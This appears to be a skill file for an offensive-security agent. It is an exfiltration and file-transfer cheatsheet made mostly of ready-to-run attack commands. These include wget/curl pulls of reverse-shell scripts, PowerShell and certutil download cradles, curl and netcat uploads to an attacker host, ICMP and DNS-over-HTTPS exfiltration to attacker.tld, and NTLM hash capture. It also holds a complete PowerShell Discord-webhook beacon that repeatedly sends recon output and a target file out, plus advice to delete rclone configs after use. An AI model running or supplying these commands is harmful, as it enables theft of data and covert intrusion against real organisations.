---
name: exfiltration
description: Data exfiltration and file transfer cheatsheet — HTTP/SMB/FTP/DNS channels, Python HTTP server, impacket-smbserver, PowerShell download cradles, certutil, base64 encoding, and covert channel techniques.
trigger: exfiltration, data exfil, file transfer, download cradle, powershell download, python http server, impacket smbserver, dns exfil, curl upload, wget, certutil, bitsadmin, data transfer, exfiltrate, upload file, download file, nc file transfer, base64 transfer
---

# Exfiltration & File Transfer Cheatsheet

## ARTEX environment fit

`impacket-smbserver`/`smbserver.py` genuinely work (python3-impacket is installed), as do the Python
HTTP-server and pip-installable options (python3 is present). `goshs` and `rclone` are not pre-installed
but are single static binaries, fetchable via `curl`/`wget` where the engagement's egress allowlist
permits. Windows-targeted sections (certutil, bitsadmin, PowerShell cradles, the VBScript/debug.exe
fallbacks) describe commands to run **on an already-reached Windows target**, not inside ARTEX itself.

## Commonly Whitelisted Domains

Use [https://lots-project.com/](https://lots-project.com/) to find commonly whitelisted domains that can be abused for exfiltration blending.

---

## Base64 Encoding (Copy & Paste Transfer)

### Linux
```bash
base64 -w0 <file>      # Encode file (no line wraps)
base64 -d file          # Decode file
```

### Windows (certutil)
```cmd
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

---

## HTTP / HTTPS File Transfer

### Download — Linux
```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py    # FreeBSD
```

### Download — Windows (cmd / PowerShell)
```cmd
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/file.pdf C:\downloads\file.pdf
```

```powershell
# .NET WebClient
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")

# Invoke-WebRequest
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

# BITS transfer (slow/background, blends with Windows Update traffic)
Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### Serve Files — Python HTTP Server (attacker side)
```bash
# Python 3 — serve current directory on port 8000
python3 -m http.server 8000

# Python 2
python -m SimpleHTTPServer 8000
```

### Upload Files to Attacker Server
```bash
# Install and run uploadserver module (supports file uploads via POST)
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
python3 -m uploadserver --basic-auth hello:world

# Send file (victim -> attacker)
curl -X POST http://ATTACKER_HOST/upload -F 'files=@file.txt'
# With basic auth:
curl -X POST http://ATTACKER_HOST/upload -F 'files=@file.txt' -u hello:world
```

### HTTPS Server (Python)
```python
# Generate cert first:
#   openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes

### Python 3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()

### Flask (ad-hoc TLS)
from flask import Flask, redirect, request
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
```

---

## goshs — Single-Binary Swiss Army HTTP/SMB/DNS/SMTP Server

[goshs](https://github.com/patrickhener/goshs) is a drop-in replacement for `python3 -m http.server` with upload, download, WebDAV, SFTP, SMB, TLS, auth, share links, and OOB callback features.

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes from connecting clients
goshs -smb -smb-domain CORP

# DNS callback server (OOB exfiltration)
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain attacker.tld

# Combined DNS + SMTP OOB
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain attacker.tld

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

---

## SMB

### Attacker — impacket-smbserver (Linux)
```bash
# Share current directory (SMBv2 support)
impacket-smbserver -smb2support kali `pwd`

# Share a specific folder
smbserver.py -smb2support name /path/folder

# With credentials (required for newer Windows 10/11)
impacket-smbserver -smb2support -user test -password test test `pwd`
```

### Attacker — Samba (Linux, persistent share)
```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb

# Append to /etc/samba/smb.conf:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes

service smbd restart
```

### Victim — Windows (connect to SMB share)
```cmd
\\10.10.14.14\path\to\exe
net use z: \\10.10.14.14\test /user:test test
```

```powershell
New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
cd new_disk:
```

---

## FTP

### FTP Server — Python (pyftpdlib)
```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### FTP Server — NodeJS
```bash
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### FTP Server — pure-ftpd (Linux)
```bash
apt-get update && apt-get install pure-ftp

# Configure:
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### FTP Client — Windows (scriptable, no GUI)
```cmd
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

---

## SCP

The attacker must have SSHd running.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename> .
```

---

## SSHFS (Mount Victim Directory on Attacker)

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <TargetUser>@<TargetIP>:<RemoteFolder>/ /mnt/sshfs/
```

---

## Netcat (NC) File Transfer

### Basic
```bash
# Attacker — receive
nc -lvnp 4444 > received_file

# Victim — send
nc -vn <ATTACKER_IP> 4444 < exfil_file
```

### Via /dev/tcp (no nc required on victim)

**Download file from victim:**
```bash
# Attacker
nc -lvnp 80 > file

# Victim
cat /path/file > /dev/tcp/10.10.10.10/80
```

**Upload file to victim:**
```bash
# Attacker (send)
nc -w5 -lvnp 80 < file_to_send.txt

# Victim (receive)
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

---

## ICMP (Covert Channel)

Exfiltrate file contents 4 bytes per ICMP ping (can be increased to ~16 bytes):

```bash
# Victim — send
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <ATTACKER_IP>; done
```

```python
# Attacker — receive (Scapy)
from scapy.all import *

def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:]
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

---

## DNS Exfiltration

### Classic DNS Tunneling Tools
- `iodine` — IP-over-DNS tunnel
- `dnscat2` — bidirectional encrypted DNS C2

### DNS over HTTPS (DoH) Exfiltration

When UDP/53 is blocked but HTTPS is allowed, wrap DNS-label exfil inside DoH requests. Keeps traffic inside HTTPS to the resolver, avoiding raw UDP/53 signatures.

```bash
# Victim — encode, split into DNS labels, send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

On the authoritative DNS server for `exf.attacker.tld`, sort queries by numeric prefix and reconstruct the Base32 stream.

---

## SMTP (Data via Email)

If SMTP is reachable outbound, stand up a debugging SMTP listener:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

Use goshs for a quick SMTP OOB callback server:

```bash
goshs -smtp -smtp-domain attacker.tld
```

---

## TFTP

Default in Windows XP and Server 2003. Must be explicitly added on modern Windows.

### Attacker — TFTP server (Python)
```bash
pip install ptftpd
ptftpd -p 69 tap0 .    # ptftpd -p <PORT> <IFACE> <FOLDER>
```

### Attacker — atftpd
```bash
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/to/nc.exe /tftp
```

### Victim — download via TFTP
```bash
tftp -i <KALI-IP> get nc.exe
```

---

## Webhooks (Discord / Slack / Teams) — C2 & Exfiltration

Webhooks are write-only HTTPS endpoints accepted by commonly-whitelisted SaaS domains. No OAuth or API keys required. Useful for low-friction beaconing and exfiltration.

- Discord endpoint format: `https://discord.com/api/webhooks/<id>/<token>`
- POST `multipart/form-data` with `payload_json` part (`{"content":"..."}`) and optional `file` part
- HTTP 204 / 200 confirms delivery

### PowerShell PoC — Discord Beacon + File Exfil Loop
```powershell
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = "file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "Beacon | User: $env:USERNAME | Host: $env:COMPUTERNAME"
    Send-DiscordText -Text $beacon

    # Every 2nd iteration: folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue |
                     Select-Object -First 3 -ExpandProperty Name
            if ($items) { "$d: " + ($items -join ", ") }
        }
        Send-DiscordText -Text ($acc -join "`n")
    }

    # Every 3rd: targeted file exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: recon dump
    if ($ctr % 4 -eq 0) {
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami: $(whoami)`r`n$(ipconfig | Out-String)" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- Slack and Teams incoming webhooks follow the same pattern; adjust the URL and JSON schema.
- Discord Desktop caches webhook artifacts locally — useful for DFIR.

---

## Rclone — Cloud / Object-Storage Exfiltration

Stage loot locally, then sync to cloud storage to mimic legitimate backups. Supports S3, WebDAV, Google Drive, Mega, and many others.

```bash
# 1) Configure storage backend (interactive)
rclone config    # e.g. remote: S3/WebDAV/Drive/Mega

# 2) Wrap with client-side encryption (encrypts content + filenames)
rclone config    # e.g. secret -> crypt wrapping remote:path

# 3) Optional: chunker overlay for large files or object-size limits
rclone config    # e.g. overlay -> chunker wrapping secret:

# 4) Upload staged loot
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M

# Using chunker wrapper:
rclone copy /loot overlay:$(hostname)-$(date +%F) \
  --transfers 2 --bwlimit 4M
```

Notes:
- `crypt` encrypts both file contents and filenames.
- `chunker` transparently splits and reassembles large files.
- `rclone.conf` stores crypt secrets in obscured (not strong) form — delete the config after the operation.
- For a full example staging loot in `C:\Users\Public` before rclone upload, see the dll-hijacking / staged-sideloading workflow.

---

## PHP One-Liner Download

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

---

## VBScript wget Substitute (Windows, no PowerShell)

Build the script on the victim via `echo` commands, then execute with `cscript`:

```bash
# Attacker — serve file
python -m SimpleHTTPServer 80
```

```cmd
# Victim — build wget.vbs
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs

# Execute
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

---

## debug.exe (Legacy — Windows XP/2003, max 64 KB)

`debug.exe` can reconstruct binaries from hex dumps. Useful when no other transfer mechanism exists on very old systems.

```bash
# Attacker — prepare (shrink binary first)
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Copy-paste the output hex text into the target Windows shell. A file called `nc.exe` will be rebuilt from the hex script.

---

## Quick Reference — Channel Selection

| Scenario | Recommended Method |
|---|---|
| HTTP available outbound | Python HTTP server + wget/curl/PowerShell |
| Only HTTPS allowed | HTTPS Python server or goshs -s |
| SMB available on LAN | impacket-smbserver |
| No inbound ports on attacker | Discord/Slack webhook exfil |
| DNS only | dnscat2, iodine, or DoH base32 method |
| Air-gapped / copy-paste only | Base64 (certutil or base64) |
| Cloud backup channel | Rclone with crypt wrapper |
| Legacy Windows (no PowerShell) | VBScript wget / FTP script / debug.exe |
| ICMP only | xxd + ping + Scapy receiver |
| Blending with Windows Update | BITS transfer (bitsadmin / Start-BitsTransfer) |

---

## References

- [LOTS Project — Whitelisted domains for exfil](https://lots-project.com/)
- [goshs](https://github.com/patrickhener/goshs)
- [Rclone crypt backend](https://rclone.org/crypt/)
- [Google Public DNS — DNS over HTTPS](https://developers.google.com/speed/public-dns/docs/doh)
- [Transferring Files to Windows — PentestBook](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [Discord Webhook API](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [Discord Cache Forensics](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
